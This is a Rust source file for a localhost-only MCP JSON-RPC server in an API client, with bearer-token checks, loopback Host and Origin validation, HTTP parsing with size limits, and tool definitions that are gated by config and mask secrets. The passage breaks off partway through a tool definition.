//! Opt-in local MCP (Model Context Protocol, JSON-RPC 2.0 Streamable HTTP) server.
//!
//! Zero new dependencies: uses `std::net::TcpListener`, `serde`/`serde_json`, `reqwest::Url`,
//! and `base64` (all already present in `Cargo.toml`).

use std::collections::HashMap;
use std::fs::OpenOptions;
use std::io::{ErrorKind, Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::Path;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::thread::JoinHandle;
use std::time::Duration;

use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};

const CONFIG_FILE: &str = "mcp-config.json";
const DEFAULT_PORT: u16 = 47891;
const PROTOCOL_VERSION: &str = "2025-03-26";
const MAX_HEADER_BYTES: usize = 64 * 1024;
const MAX_BODY_BYTES: usize = 2 * 1024 * 1024;
const MAX_CONCURRENT_CONNS: usize = 32;
const ACCEPT_POLL_INTERVAL: Duration = Duration::from_millis(20);
const IO_TIMEOUT: Duration = Duration::from_secs(5);
const MASK: &str = "********";
const REDACTED: &str = "[REDACTED]";
const ALLOWED_METHODS: [&str; 7] = ["GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"];
const PUBLIC_AUTH_KEYS: [&str; 5] = ["username", "in", "add_to", "prefix", "type"];
const SENSITIVE_HEADER_EXACT: [&str; 7] = [
    "authorization",
    "proxy-authorization",
    "x-api-key",
    "api-key",
    "x-auth-token",
    "cookie",
    "set-cookie",
];
const SENSITIVE_HEADER_SUBSTRINGS: [&str; 6] =
    ["token", "secret", "api-key", "apikey", "password", "auth"];

// ---------- Public config & status types ----------

fn default_port() -> u16 {
    DEFAULT_PORT
}

#[derive(Serialize, Deserialize, Clone, Debug)]
pub struct McpConfig {
    #[serde(default)]
    pub enabled: bool,
    #[serde(default = "default_port")]
    pub port: u16,
    #[serde(default = "generate_token")]
    pub token: String,
    #[serde(default)]
    pub allow_write: bool,
    #[serde(default)]
    pub allow_send: bool,
}

impl Default for McpConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            port: DEFAULT_PORT,
            token: generate_token(),
            allow_write: false,
            allow_send: false,
        }
    }
}

#[derive(Serialize, Clone, Debug)]
pub struct McpStatus {
    pub enabled: bool,
    pub running: bool,
    pub port: u16,
    pub url: String,
    pub token: String,
    pub allow_write: bool,
    pub allow_send: bool,
    pub error: Option<String>,
}

/// Callback interface implemented by `main.rs` to route MCP tool calls to either
/// `LocalStore` or Team Mode `api_call` + `reqwest` send.
pub trait McpBackend: Send + Sync + 'static {
    fn api(&self, method: &str, path: &str, body: Option<Value>) -> Result<Value, String>;
    fn send_http(
        &self,
        method: &str,
        url: &str,
        headers: Vec<(String, String)>,
        body: Option<String>,
    ) -> Result<Value, String>;
    fn log_console(&self, method: &str, url: &str, status: Option<u16>, note: &str);
}

// ---------- Token & config persistence ----------

/// Generates a 32-byte (64 hex character) token.
/// Reads from `/dev/urandom` on Unix; mixes 4 independent `RandomState` instances otherwise.
pub fn generate_token() -> String {
    let mut bytes = [0u8; 32];
    #[cfg(unix)]
    {
        use std::fs::File;
        if let Ok(mut f) = File::open("/dev/urandom") {
            if f.read_exact(&mut bytes).is_ok() {
                return hex_encode(&bytes);
            }
        }
    }
    fill_random_state_entropy(&mut bytes);
    hex_encode(&bytes)
}

fn fill_random_state_entropy(out: &mut [u8; 32]) {
    use std::collections::hash_map::RandomState;
    use std::hash::{BuildHasher, Hasher};

    let pid = std::process::id();
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let addr = out.as_ptr() as usize;

    for (i, chunk) in out.chunks_exact_mut(8).enumerate() {
        let mut hasher = RandomState::new().build_hasher();
        hasher.write_usize(i);
        hasher.write_u32(pid);
        hasher.write_u128(nanos);
        hasher.write_usize(addr);
        chunk.copy_from_slice(&hasher.finish().to_le_bytes());
    }
}

fn hex_encode(bytes: &[u8]) -> String {
    const HEX: &[u8; 16] = b"0123456789abcdef";
    let mut s = String::with_capacity(bytes.len() * 2);
    for &b in bytes {
        s.push(HEX[(b >> 4) as usize] as char);
        s.push(HEX[(b & 0x0f) as usize] as char);
    }
    s
}

pub fn load_config(dir: Option<&Path>) -> McpConfig {
    let Some(d) = dir else {
        return McpConfig::default();
    };
    let path = d.join(CONFIG_FILE);
    let Ok(text) = std::fs::read_to_string(&path) else {
        return McpConfig::default();
    };
    let mut cfg: McpConfig = match serde_json::from_str(&text) {
        Ok(c) => c,
        Err(_) => return McpConfig::default(),
    };
    if cfg.token.trim().is_empty() {
        cfg.token = generate_token();
    }
    cfg
}

/// Atomically writes `mcp-config.json` via a PID-scoped temp file with mode `0o600` on Unix.
pub fn save_config(dir: Option<&Path>, cfg: &McpConfig) -> Result<(), String> {
    let Some(d) = dir else {
        return Ok(());
    };
    std::fs::create_dir_all(d).map_err(|e| format!("Could not create config directory: {e}"))?;
    let data = serde_json::to_string_pretty(cfg)
        .map_err(|e| format!("Could not serialize MCP config: {e}"))?;
    let tmp = d.join(format!("{CONFIG_FILE}.{}.tmp", std::process::id()));
    let dest = d.join(CONFIG_FILE);

    let write_res = (|| -> std::io::Result<()> {
        let mut opts = OpenOptions::new();
        opts.write(true).create(true).truncate(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            opts.mode(0o600);
        }
        let mut file = opts.open(&tmp)?;
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            file.set_permissions(std::fs::Permissions::from_mode(0o600))?;
        }
        file.write_all(data.as_bytes())?;
        file.sync_all()?;
        Ok(())
    })();

    if let Err(e) = write_res {
        let _ = std::fs::remove_file(&tmp);
        return Err(format!("Could not write MCP config: {e}"));
    }
    if let Err(e) = std::fs::rename(&tmp, &dest) {
        let _ = std::fs::remove_file(&tmp);
        return Err(format!("Could not save MCP config: {e}"));
    }
    Ok(())
}

// ---------- Server lifecycle ----------

struct ServerInner {
    running: Arc<AtomicBool>,
    stop: Arc<AtomicBool>,
    port: u16,
    error: Option<String>,
    handle: Option<JoinHandle<()>>,
}

impl ServerInner {
    fn idle() -> Self {
        Self {
            running: Arc::new(AtomicBool::new(false)),
            stop: Arc::new(AtomicBool::new(true)),
            port: DEFAULT_PORT,
            error: None,
            handle: None,
        }
    }
}

pub struct McpServer {
    inner: Mutex<ServerInner>,
}

impl Default for McpServer {
    fn default() -> Self {
        Self::new()
    }
}

impl Drop for McpServer {
    fn drop(&mut self) {
        self.stop();
    }
}

impl McpServer {
    pub fn new() -> Self {
        Self {
            inner: Mutex::new(ServerInner::idle()),
        }
    }

    pub fn start(&self, mut cfg: McpConfig, backend: Arc<dyn McpBackend>) -> Result<(), String> {
        self.stop();

        if cfg.token.trim().is_empty() {
            let msg = "MCP token must not be empty.".to_string();
            if let Ok(mut inner) = self.inner.lock() {
                inner.error = Some(msg.clone());
                inner.port = cfg.port;
            }
            return Err(msg);
        }

        let listener = match TcpListener::bind(("127.0.0.1", cfg.port)) {
            Ok(l) => l,
            Err(e) => {
                let msg = format!("Could not bind MCP server on 127.0.0.1:{}: {e}", cfg.port);
                if let Ok(mut inner) = self.inner.lock() {
                    inner.error = Some(msg.clone());
                    inner.port = cfg.port;
                    inner.running.store(false, Ordering::Release);
                }
                return Err(msg);
            }
        };

        if let Err(e) = listener.set_nonblocking(true) {
            let msg = format!("Could not configure MCP listener: {e}");
            if let Ok(mut inner) = self.inner.lock() {
                inner.error = Some(msg.clone());
                inner.port = cfg.port;
            }
            return Err(msg);
        }

        let bound_port = listener.local_addr().map(|a| a.port()).unwrap_or(cfg.port);
        cfg.port = bound_port;

        let stop = Arc::new(AtomicBool::new(false));
        let running = Arc::new(AtomicBool::new(true));
        let active_conns = Arc::new(AtomicUsize::new(0));

        let t_stop = stop.clone();
        let t_running = running.clone();
        let t_cfg = cfg.clone();

        let handle = std::thread::Builder::new()
            .name("dakiya-mcp".to_string())
            .spawn(move || {
                while !t_stop.load(Ordering::Acquire) {
                    match listener.accept() {
                        Ok((stream, _addr)) => {
                            if active_conns.load(Ordering::Acquire) >= MAX_CONCURRENT_CONNS {
                                let mut s = stream;
                                let _ = s.set_nonblocking(false);
                                let _ = s.set_write_timeout(Some(IO_TIMEOUT));
                                let _ = write_http_response(
                                    &mut s,
                                    503,
                                    "Service Unavailable",
                                    "text/plain; charset=utf-8",
                                    b"Too many concurrent connections",
                                    &[],
                                );
                                continue;
                            }
                            active_conns.fetch_add(1, Ordering::AcqRel);
                            let guard_counter = active_conns.clone();
                            let c_cfg = t_cfg.clone();
                            let c_backend = backend.clone();
                            let spawned = std::thread::Builder::new()
                                .name("dakiya-mcp-conn".to_string())
                                .spawn(move || {
                                    let _guard = ConnGuard(guard_counter);
                                    handle_connection(stream, &c_cfg, c_backend.as_ref());
                                });
                            if spawned.is_err() {
                                active_conns.fetch_sub(1, Ordering::AcqRel);
                            }
                        }
                        Err(ref e) if e.kind() == ErrorKind::WouldBlock => {
                            std::thread::sleep(ACCEPT_POLL_INTERVAL);
                        }
                        Err(_) => {
                            std::thread::sleep(Duration::from_millis(50));
                        }
                    }
                }
                t_running.store(false, Ordering::Release);
            })
            .map_err(|e| {
                running.store(false, Ordering::Release);
                let msg = format!("Could not spawn MCP server thread: {e}");
                if let Ok(mut inner) = self.inner.lock() {
                    inner.error = Some(msg.clone());
                }
                msg
            })?;

        let mut inner = self
            .inner
            .lock()
            .map_err(|_| "MCP server lock poisoned.".to_string())?;
        inner.running = running;
        inner.stop = stop;
        inner.port = bound_port;
        inner.error = None;
        inner.handle = Some(handle);
        Ok(())
    }

    pub fn stop(&self) {
        let (handle, running) = {
            let Ok(mut inner) = self.inner.lock() else {
                return;
            };
            inner.stop.store(true, Ordering::Release);
            (inner.handle.take(), inner.running.clone())
        };
        if let Some(h) = handle {
            let _ = h.join();
        }
        running.store(false, Ordering::Release);
    }

    pub fn status(&self, cfg: &McpConfig) -> McpStatus {
        let (running, bound_port, error) = match self.inner.lock() {
            Ok(inner) => {
                let is_running = inner.running.load(Ordering::Acquire);
                let port = if is_running { inner.port } else { cfg.port };
                (is_running, port, inner.error.clone())
            }
            Err(_) => (
                false,
                cfg.port,
                Some("MCP server lock poisoned.".to_string()),
            ),
        };
        McpStatus {
            enabled: cfg.enabled,
            running,
            port: bound_port,
            url: format!("http://127.0.0.1:{bound_port}/mcp"),
            token: cfg.token.clone(),
            allow_write: cfg.allow_write,
            allow_send: cfg.allow_send,
            error,
        }
    }
}

struct ConnGuard(Arc<AtomicUsize>);

impl Drop for ConnGuard {
    fn drop(&mut self) {
        self.0.fetch_sub(1, Ordering::AcqRel);
    }
}

// ---------- Security & HTTP/1.1 handling ----------

fn constant_time_eq(a: &[u8], b: &[u8]) -> bool {
    let mut diff: u8 = (a.len() != b.len()) as u8;
    let max_len = a.len().max(b.len());
    for i in 0..max_len {
        let x = if i < a.len() { a[i] } else { 0 };
        let y = if i < b.len() { b[i] } else { 0 };
        diff |= x ^ y;
    }
    diff == 0
}

fn is_allowed_origin(origin: &str) -> bool {
    let lower = origin.trim().to_ascii_lowercase();
    for prefix in ["http://127.0.0.1", "http://localhost"] {
        if let Some(rest) = lower.strip_prefix(prefix) {
            if rest.is_empty() || rest.starts_with('/') {
                return true;
            }
            if let Some(after_colon) = rest.strip_prefix(':') {
                let port_part = after_colon.split('/').next().unwrap_or(after_colon);
                if !port_part.is_empty() && port_part.bytes().all(|b| b.is_ascii_digit()) {
                    return true;
                }
            }
        }
    }
    false
}

/// Validates loopback `Host`, optional `Origin`, and constant-time `Authorization: Bearer <token>`.
fn check_headers(
    headers: &[(String, String)],
    port: u16,
    expected_token: &str,
) -> Result<(), (u16, &'static str)> {
    let hosts: Vec<&str> = headers
        .iter()
        .filter(|(k, _)| k.eq_ignore_ascii_case("host"))
        .map(|(_, v)| v.trim())
        .collect();
    if hosts.len() != 1 {
        return Err((403, "Forbidden: invalid Host header"));
    }
    let expected_ip = format!("127.0.0.1:{port}");
    let expected_name = format!("localhost:{port}");
    if !hosts[0].eq_ignore_ascii_case(&expected_ip)
        && !hosts[0].eq_ignore_ascii_case(&expected_name)
    {
        return Err((403, "Forbidden: invalid Host header"));
    }

    for (k, v) in headers {
        if k.eq_ignore_ascii_case("origin") && !is_allowed_origin(v) {
            return Err((403, "Forbidden: cross-origin request rejected"));
        }
    }

    if expected_token.is_empty() {
        return Err((401, "Unauthorized: server token is not configured"));
    }
    let auth_values: Vec<&str> = headers
        .iter()
        .filter(|(k, _)| k.eq_ignore_ascii_case("authorization"))
        .map(|(_, v)| v.trim())
        .collect();
    if auth_values.len() != 1 {
        return Err((401, "Unauthorized: missing Authorization header"));
    }
    let Some((scheme, token)) = auth_values[0].split_once(' ') else {
        return Err((401, "Unauthorized: invalid Authorization header"));
    };
    if !scheme.eq_ignore_ascii_case("bearer") {
        return Err((401, "Unauthorized: expected Bearer scheme"));
    }
    if !constant_time_eq(token.trim().as_bytes(), expected_token.as_bytes()) {
        return Err((401, "Unauthorized: invalid bearer token"));
    }
    Ok(())
}

fn handle_connection(mut stream: TcpStream, cfg: &McpConfig, backend: &dyn McpBackend) {
    let _ = stream.set_nonblocking(false);
    let _ = stream.set_read_timeout(Some(IO_TIMEOUT));
    let _ = stream.set_write_timeout(Some(IO_TIMEOUT));

    let (head_bytes, leftover) = match read_http_head(&mut stream) {
        Ok(Some(pair)) => pair,
        Ok(None) => return,
        Err((status, msg)) => {
            let _ = write_http_response(
                &mut stream,
                status,
                reason_phrase(status),
                "text/plain; charset=utf-8",
                msg.as_bytes(),
                &[],
            );
            return;
        }
    };

    let head_str = match std::str::from_utf8(&head_bytes) {
        Ok(s) => s,
        Err(_) => {
            let _ = write_http_response(
                &mut stream,
                400,
                "Bad Request",
                "text/plain; charset=utf-8",
                b"Invalid UTF-8 in HTTP headers",
                &[],
            );
            return;
        }
    };

    let mut lines = head_str.split("\r\n");
    let Some(request_line) = lines.next() else {
        let _ = write_http_response(
            &mut stream,
            400,
            "Bad Request",
            "text/plain; charset=utf-8",
            b"Empty request",
            &[],
        );
        return;
    };

    let mut parts = request_line.split_whitespace();
    let (Some(method), Some(target), Some(version)) = (parts.next(), parts.next(), parts.next())
    else {
        let _ = write_http_response(
            &mut stream,
            400,
            "Bad Request",
            "text/plain; charset=utf-8",
            b"Malformed request line",
            &[],
        );
        return;
    };
    if !version.starts_with("HTTP/1.") {
        let _ = write_http_response(
            &mut stream,
            400,
            "Bad Request",
            "text/plain; charset=utf-8",
            b"Unsupported HTTP version",
            &[],
        );
        return;
    }

    let path = target.split('?').next().unwrap_or(target);
    if path != "/mcp" {
        let _ = write_http_response(
            &mut stream,
            404,
            "Not Found",
            "text/plain; charset=utf-8",
            b"Not Found",
            &[],
        );
        return;
    }
    if method != "POST" {
        let _ = write_http_response(
            &mut stream,
            405,
            "Method Not Allowed",
            "text/plain; charset=utf-8",
            b"Method Not Allowed",
            &[("Allow", "POST")],
        );
        return;
    }

    let mut headers = Vec::new();
    for line in lines {
        if line.is_empty() {
            continue;
        }
        let Some((name, value)) = line.split_once(':') else {
            let _ = write_http_response(
                &mut stream,
                400,
                "Bad Request",
                "text/plain; charset=utf-8",
                b"Malformed header line",
                &[],
            );
            return;
        };
        headers.push((name.trim().to_ascii_lowercase(), value.trim().to_string()));
    }

    if let Err((status, msg)) = check_headers(&headers, cfg.port, &cfg.token) {
        let extra: &[(&str, &str)] = if status == 401 {
            &[("WWW-Authenticate", "Bearer")]
        } else {
            &[]
        };
        let _ = write_http_response(
            &mut stream,
            status,
            reason_phrase(status),
            "text/plain; charset=utf-8",
            msg.as_bytes(),
            extra,
        );
        return;
    }

    let body = match read_http_body(&mut stream, &headers, leftover) {
        Ok(b) => b,
        Err((status, msg)) => {
            let _ = write_http_response(
                &mut stream,
                status,
                reason_phrase(status),
                "text/plain; charset=utf-8",
                msg.as_bytes(),
                &[],
            );
            return;
        }
    };

    match handle_jsonrpc(cfg, backend, &body) {
        Some(resp) => {
            let encoded = serde_json::to_vec(&resp).unwrap_or_else(|_| {
                br#"{"jsonrpc":"2.0","id":null,"error":{"code":-32603,"message":"Internal error"}}"#
                    .to_vec()
            });
            let _ = write_http_response(&mut stream, 200, "OK", "application/json", &encoded, &[]);
        }
        None => {
            let _ = write_http_response(&mut stream, 202, "Accepted", "application/json", &[], &[]);
        }
    }
}

fn find_header_end(buf: &[u8]) -> Option<usize> {
    buf.windows(4).position(|w| w == b"\r\n\r\n")
}

fn read_http_head(
    stream: &mut TcpStream,
) -> Result<Option<(Vec<u8>, Vec<u8>)>, (u16, &'static str)> {
    let mut buf = Vec::with_capacity(4096);
    let mut chunk = [0u8; 4096];
    loop {
        match stream.read(&mut chunk) {
            Ok(0) => {
                if buf.is_empty() {
                    return Ok(None);
                }
                return Err((400, "Incomplete HTTP request"));
            }
            Ok(n) => {
                buf.extend_from_slice(&chunk[..n]);
                if let Some(pos) = find_header_end(&buf) {
                    if pos > MAX_HEADER_BYTES {
                        return Err((431, "Request headers too large"));
                    }
                    let leftover = buf[pos + 4..].to_vec();
                    buf.truncate(pos);
                    return Ok(Some((buf, leftover)));
                }
                if buf.len() > MAX_HEADER_BYTES {
                    return Err((431, "Request headers too large"));
                }
            }
            Err(e) if e.kind() == ErrorKind::Interrupted => continue,
            Err(e) if e.kind() == ErrorKind::WouldBlock || e.kind() == ErrorKind::TimedOut => {
                return Err((408, "Request timeout"));
            }
            Err(_) => return Ok(None),
        }
    }
}

fn read_http_body(
    stream: &mut TcpStream,
    headers: &[(String, String)],
    leftover: Vec<u8>,
) -> Result<Vec<u8>, (u16, &'static str)> {
    let te_values: Vec<&str> = headers
        .iter()
        .filter(|(k, _)| k == "transfer-encoding")
        .map(|(_, v)| v.as_str())
        .collect();
    let cl_values: Vec<&str> = headers
        .iter()
        .filter(|(k, _)| k == "content-length")
        .map(|(_, v)| v.as_str())
        .collect();

    if !te_values.is_empty() && !cl_values.is_empty() {
        return Err((400, "Conflicting Transfer-Encoding and Content-Length"));
    }

    if !te_values.is_empty() {
        if te_values.len() != 1 || !te_values[0].eq_ignore_ascii_case("chunked") {
            return Err((501, "Unsupported Transfer-Encoding"));
        }
        return read_chunked_body(stream, leftover);
    }

    let content_len = if cl_values.is_empty() {
        0
    } else {
        let parsed = cl_values[0]
            .trim()
            .parse::<usize>()
            .map_err(|_| (400, "Invalid Content-Length"))?;
        for extra in &cl_values[1..] {
            let p = extra
                .trim()
                .parse::<usize>()
                .map_err(|_| (400, "Invalid Content-Length"))?;
            if p != parsed {
                return Err((400, "Conflicting Content-Length headers"));
            }
        }
        parsed
    };

    if content_len > MAX_BODY_BYTES {
        return Err((413, "Request body exceeds 2 MB limit"));
    }

    let mut body = leftover;
    if body.len() > content_len {
        body.truncate(content_len);
        return Ok(body);
    }
    body.reserve(content_len - body.len());
    let mut chunk = [0u8; 8192];
    while body.len() < content_len {
        let want = (content_len - body.len()).min(chunk.len());
        match stream.read(&mut chunk[..want]) {
            Ok(0) => return Err((400, "Unexpected EOF reading request body")),
            Ok(n) => body.extend_from_slice(&chunk[..n]),
            Err(e) if e.kind() == ErrorKind::Interrupted => continue,
            Err(_) => return Err((408, "Timeout reading request body")),
        }
    }
    Ok(body)
}

fn read_chunked_body(
    stream: &mut TcpStream,
    mut buf: Vec<u8>,
) -> Result<Vec<u8>, (u16, &'static str)> {
    let mut out = Vec::new();
    let mut pos = 0usize;
    let mut scratch = [0u8; 8192];

    let read_more = |stream: &mut TcpStream,
                     buf: &mut Vec<u8>,
                     scratch: &mut [u8; 8192]|
     -> Result<(), (u16, &'static str)> {
        loop {
            match stream.read(scratch) {
                Ok(0) => return Err((400, "Unexpected EOF in chunked body")),
                Ok(n) => {
                    buf.extend_from_slice(&scratch[..n]);
                    if buf.len() > MAX_BODY_BYTES + MAX_HEADER_BYTES {
                        return Err((413, "Request body exceeds 2 MB limit"));
                    }
                    return Ok(());
                }
                Err(e) if e.kind() == ErrorKind::Interrupted => continue,
                Err(_) => return Err((408, "Timeout reading chunked body")),
            }
        }
    };

    loop {
        let line_end = loop {
            if let Some(rel) = buf[pos..].windows(2).position(|w| w == b"\r\n") {
                break pos + rel;
            }
            read_more(stream, &mut buf, &mut scratch)?;
        };
        let size_line = std::str::from_utf8(&buf[pos..line_end])
            .map_err(|_| (400, "Invalid chunk size line"))?;
        let size_hex = size_line.split(';').next().unwrap_or(size_line).trim();
        let chunk_len =
            usize::from_str_radix(size_hex, 16).map_err(|_| (400, "Invalid chunk size"))?;
        pos = line_end + 2;

        if chunk_len == 0 {
            return Ok(out);
        }
        if out
            .len()
            .checked_add(chunk_len)
            .is_none_or(|n| n > MAX_BODY_BYTES)
        {
            return Err((413, "Request body exceeds 2 MB limit"));
        }
        while buf.len() - pos < chunk_len + 2 {
            read_more(stream, &mut buf, &mut scratch)?;
        }
        out.extend_from_slice(&buf[pos..pos + chunk_len]);
        pos += chunk_len;
        if &buf[pos..pos + 2] != b"\r\n" {
            return Err((400, "Malformed chunk terminator"));
        }
        pos += 2;
        if pos > 65536 {
            buf.drain(..pos);
            pos = 0;
        }
    }
}

fn reason_phrase(status: u16) -> &'static str {
    match status {
        200 => "OK",
        202 => "Accepted",
        400 => "Bad Request",
        401 => "Unauthorized",
        403 => "Forbidden",
        404 => "Not Found",
        405 => "Method Not Allowed",
        408 => "Request Timeout",
        413 => "Payload Too Large",
        431 => "Request Header Fields Too Large",
        501 => "Not Implemented",
        503 => "Service Unavailable",
        _ => "Error",
    }
}

fn write_http_response(
    stream: &mut TcpStream,
    status: u16,
    reason: &str,
    content_type: &str,
    body: &[u8],
    extra_headers: &[(&str, &str)],
) -> std::io::Result<()> {
    let mut header = format!(
        "HTTP/1.1 {status} {reason}\r\nContent-Type: {content_type}\r\nContent-Length: {}\r\nCache-Control: no-store\r\nX-Content-Type-Options: nosniff\r\nConnection: close\r\n",
        body.len()
    );
    for (k, v) in extra_headers {
        header.push_str(&format!("{k}: {v}\r\n"));
    }
    header.push_str("\r\n");
    stream.write_all(header.as_bytes())?;
    if !body.is_empty() {
        stream.write_all(body)?;
    }
    stream.flush()
}

// ---------- JSON-RPC 2.0 protocol handler ----------

fn jsonrpc_result(id: Value, result: Value) -> Value {
    json!({
        "jsonrpc": "2.0",
        "id": id,
        "result": result,
    })
}

fn jsonrpc_error(id: Value, code: i64, message: impl Into<String>) -> Value {
    json!({
        "jsonrpc": "2.0",
        "id": id,
        "error": {
            "code": code,
            "message": message.into(),
        }
    })
}

fn tool_ok(val: Value) -> Value {
    let text = serde_json::to_string_pretty(&val).unwrap_or_else(|_| val.to_string());
    json!({
        "content": [{ "type": "text", "text": text }],
        "isError": false,
    })
}

fn tool_err(message: impl Into<String>) -> Value {
    json!({
        "content": [{ "type": "text", "text": message.into() }],
        "isError": true,
    })
}

/// Processes a single JSON-RPC 2.0 request body.
/// Returns `None` for notifications (which HTTP maps to `202 Accepted` with empty body).
pub fn handle_jsonrpc(cfg: &McpConfig, backend: &dyn McpBackend, body: &[u8]) -> Option<Value> {
    let req: Value = match serde_json::from_slice(body) {
        Ok(v) => v,
        Err(_) => return Some(jsonrpc_error(Value::Null, -32700, "Parse error")),
    };
    let Some(obj) = req.as_object() else {
        return Some(jsonrpc_error(
            Value::Null,
            -32600,
            "Invalid Request: expected a single JSON object",
        ));
    };

    let id = obj.get("id").cloned();
    if obj.get("jsonrpc").and_then(Value::as_str) != Some("2.0") {
        return Some(jsonrpc_error(
            id.unwrap_or(Value::Null),
            -32600,
            "Invalid Request: jsonrpc must be \"2.0\"",
        ));
    }

    let Some(method) = obj.get("method").and_then(Value::as_str) else {
        return Some(jsonrpc_error(
            id.unwrap_or(Value::Null),
            -32600,
            "Invalid Request: missing method",
        ));
    };

    if method.starts_with("notifications/") || id.is_none() {
        return None;
    }
    let id = id.unwrap();
    let params = obj.get("params").cloned().unwrap_or_else(|| json!({}));

    match method {
        "initialize" => Some(jsonrpc_result(
            id,
            json!({
                "protocolVersion": PROTOCOL_VERSION,
                "capabilities": { "tools": {} },
                "serverInfo": {
                    "name": "dakiya",
                    "version": env!("CARGO_PKG_VERSION"),
                },
            }),
        )),
        "ping" => Some(jsonrpc_result(id, json!({}))),
        "tools/list" => Some(jsonrpc_result(id, json!({ "tools": list_tools(cfg) }))),
        "tools/call" => {
            let Some(name) = params.get("name").and_then(Value::as_str) else {
                return Some(jsonrpc_error(
                    id,
                    -32602,
                    "Invalid params: missing tool name",
                ));
            };
            let args = match params.get("arguments") {
                None | Some(Value::Null) => json!({}),
                Some(v) if v.is_object() => v.clone(),
                Some(_) => {
                    return Some(jsonrpc_error(
                        id,
                        -32602,
                        "Invalid params: arguments must be an object",
                    ));
                }
            };
            Some(match dispatch_tool(cfg, backend, name, &args) {
                Ok(result_val) => jsonrpc_result(id, result_val),
                Err((code, msg)) => jsonrpc_error(id, code, msg),
            })
        }
        other => Some(jsonrpc_error(
            id,
            -32601,
            format!("Method not found: {other}"),
        )),
    }
}

// ---------- Tool definitions & masking ----------

fn tool_def(name: &str, description: &str, properties: Value, required: &[&str]) -> Value {
    json!({
        "name": name,
        "description": description,
        "inputSchema": {
            "type": "object",
            "properties": properties,
            "required": required,
        },
    })
}

fn list_tools(cfg: &McpConfig) -> Vec<Value> {
    let mut tools = vec![
        tool_def(
            "list_workspaces",
            "List workspaces accessible in Dakiya.",
            json!({}),
            &[],
        ),
        tool_def(
            "list_collections",
            "List collections inside a workspace.",
            json!({
                "workspace_id": { "type": "integer", "description": "Workspace ID" }
            }),
            &["workspace_id"],
        ),
        tool_def(
            "list_folders",
            "List folders inside a collection.",
            json!({
                "collection_id": { "type": "integer", "description": "Collection ID" }
            }),
            &["collection_id"],
        ),
        tool_def(
            "list_requests",
            "List requests inside a collection (auth and sensitive header secrets are masked).",
            json!({
                "collection_id": { "type": "integer", "description": "Collection ID" }
            }),
            &["collection_id"],
        ),
        tool_def(
            "get_request",
            "Get a single request by ID (auth and sensitive header secrets are masked).",
            json!({
                "request_id": { "type": "integer", "description": "Request ID" }
            }),
            &["request_id"],
        ),
        tool_def(
            "list_environments",
            "List environments inside a workspace.",
            json!({
                "workspace_id": { "type": "integer", "description": "Workspace ID" }
            }),
            &["workspace_id"],
        ),
        tool_def(
            "list_variables",
            "List environment and/or collection variables (secret values are always masked).",
            json!({
                "environment_id": { "type": "integer", "description": "Optional environment ID" },
                "collection_id": { "type": "integer", "description": "Optional collection ID" }
            }),
            &[],
        ),
        tool_def(
            "list_saved_responses",
            "List saved response summaries for a collection.",
            json!({
                "collection_id": { "type": "integer", "description": "Collection ID" }
            }),
            &["collection_id"],
        ),
        tool_def(
            "get_saved_response",
            "Get a single saved response by ID.",
            json!({
                "saved_response_id": { "type": "integer", "description": "Saved response ID" }
            }),
            &["saved_response_id"],
        ),
    ];

    if cfg.allow_write {
        tools.extend([
            tool_def(
                "create_collection",
                "Create a new collection in a workspace.",
                json!({
                    "workspace_id": { "type": "integer" },
                    "name": { "type": "string" }
                }),
                &["workspace_id", "name"],
            ),
            tool_def(
                "delete_collection",
                "Delete a collection by ID.",
                json!({
                    "collection_id": { "type": "integer" }
                }),
                &["collection_id"],
            ),
            tool_def(
                "create_folder",
                "Create a new folder in a collection.",
                json!({
                    "collection_id": { "type": "integer" },
                    "name": { "type": "string" },
                    "parent_id": { "type": ["integer", "null"] },
                    "position": { "type": "integer" }
                }),
                &["collection_id", "name"],
            ),
            tool_def(
                "delete_folder",
                "Delete a folder by ID.",
                json!({
                    "folder_id": { "type": "integer" }
                }),
                &["folder_id"],
            ),
            tool_def(
                "create_request",
                "Create a new saved request in a collection.",
                json!({
                    "collection_id": { "type": "integer" },
                    "folder_id": { "type": ["integer", "null"] },
                    "name": { "type": "string" },
                    "method": { "type": "string" },
                    "url": { "type": "string" },
                    "params": { "type": "array" },
                    "headers": { "type": "array" },
                    "body_type": { "type": "string" },
                    "body_raw": { "type": "string" },
                    "body_fields": { "type": "array" },
                    "auth_type": { "type": "string" },
                    "auth_config": { "type": "object" },
                    "position": { "type": "integer" }
                }),
                &["collection_id", "name", "method", "url"],
            ),
            tool_def(
                "update_request",
                "Update fields on an existing saved request.",
                json!({
                    "request_id": { "type": "integer" },
                    "folder_id": { "type": ["integer", "null"] },
                    "name": { "type": "string" },
                    "method": { "type": "string" },
                    "url": { "type": "string" },
                    "params": { "type": "array" },
                    "headers": { "type": "array" },
                    "body_type": { "type": "string" },
                    "body_raw": { "type": "string" },
                    "body_fields": { "type": "array" },
                    "auth_type": { "type": "string" },
                    "auth_config": { "type": "object" },
                    "position": { "type": "integer" }
                }),
                &["request_id"],
            ),
            tool_def(
                "delete_request",
                "Delete a saved request by ID.",
                json!({
                    "request_id": { "type": "integer" }
                }),
                &["request_id"],
            ),
            tool_def(
                "create_environment",
                "Create a new environment in a workspace.",
                json!({
                    "workspace_id": { "type": "integer" },
                    "name": { "type": "string" }
                }),
                &["workspace_id", "name"],
            ),
            tool_def(
                "delete_environment",
                "Delete an environment by ID.",
                json!({
                    "environment_id": { "type": "integer" }
                }),
                &["environment_id"],
            ),
            tool_def(
                "upsert_variable",
                "Create or update a variable in an environment or collection.",
                json!({
                    "environment_id": { "type": ["integer", "null"] },
                    "collection_id": { "type": ["integer", "null"] },
                    "key": { "type": "string" },
                    "value": { "type": "string" },
                    "is_secret": { "type": "boolean" }
                }),
                &["key", "value"],
            ),
            tool_def(
                "delete_variable",
                "Delete a variable by ID.",
                json!({
                    "variable_id": { "type": "integer" }
                }),
                &["variable_id"],
            ),
        ]);
    }

    if cfg.allow_send {
        tools.push(tool_def(
            "send_request",
